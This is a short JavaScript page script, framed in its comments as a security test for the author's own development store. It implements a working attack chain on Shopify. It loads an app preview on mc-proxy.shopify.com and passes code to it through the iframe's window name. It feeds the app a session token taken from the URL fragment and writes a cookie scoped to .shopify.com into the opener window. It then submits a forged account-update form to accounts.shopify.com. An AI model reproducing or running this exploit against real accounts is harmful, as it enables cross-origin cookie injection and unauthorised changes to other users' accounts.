/* Security test page script for our own development store. Holds no secrets: every value comes from the address fragment at run time. */
var d0=document.getElementById('zq1742');d0.innerHTML='<p>Security test page of our own development store.</p><button id="zqgo">Open</button><pre id="zqlog" style="white-space:pre-wrap"></pre>';
(function(){
  /* m=start|top|post, i=own app product, s=own app session, t=own app token, c=own accounts cookie value, a=own authenticity token, l=locale value */
  var p=new URLSearchParams(location.hash.slice(1)), L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  var O='https://mc-proxy.shopify.com', P='/accounts/359298387/personal', done=0;
  function log(x){L.textContent+=x+'\n';}
  if(p.get('m')==='post'){ B.remove(); log('cookie written, sending the form to accounts.shopify.com'); setTimeout(post,1500); return; }
  if(p.get('m')!=='top'){ B.onclick=function(){ p.set('m','top'); window.open(location.pathname+'#'+p.toString(),'zqattack'); location.href=O+'/1251839/images/svg/InfoMinor.svg'; }; return; }
  B.remove();
  var c='_merchant_essential='+p.get('c')+'; Domain=.shopify.com; Path='+P+'; Secure; SameSite=None';
  var code='('+function(c){
    var er,n=0,i=setInterval(function(){ n++; try{ var w=parent.opener,d=w.document; if(w.location.host===location.host&&d.readyState==='complete'){ clearInterval(i); d.cookie=c;
      parent.postMessage({zq:'written',from:document.domain,url:w.location.href,isTop:w.top===w},'*'); return; } }catch(e){ er=String(e); }
      if(n>40){clearInterval(i);parent.postMessage({zq:'failed',err:er},'*');} },250);
  }+')('+JSON.stringify(c)+')';
  function post(){ var f=document.createElement('form'); f.method='POST'; f.action='https://accounts.shopify.com'+P;
    [['_method','patch'],['authenticity_token',p.get('a')],['account[language]','en'],['account[locale]',p.get('l')]].forEach(function(x){ var n=document.createElement('input'); n.type='hidden'; n.name=x[0]; n.value=x[1]; f.appendChild(n); });
    document.body.appendChild(f); f.submit(); }
  var f=document.createElement('iframe'), sent=0; f.name=code; f.style.cssText='width:100%;height:300px';
  f.src=O+'/1251839/ebay/preview/'+parseInt(p.get('i'),10)+'?embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{};
    if(d.zq){ log(JSON.stringify(d,null,1)); if(d.zq==='written'&&!done){ done=1; p.set('m','post'); opener.location.href=location.origin+location.pathname+'#'+p.toString(); } return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST'){ if(sent++<3) log('token request answered '+sent);
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:p.get('t')}}},O); } });
  d0.insertBefore(f,d0.firstChild);
})();
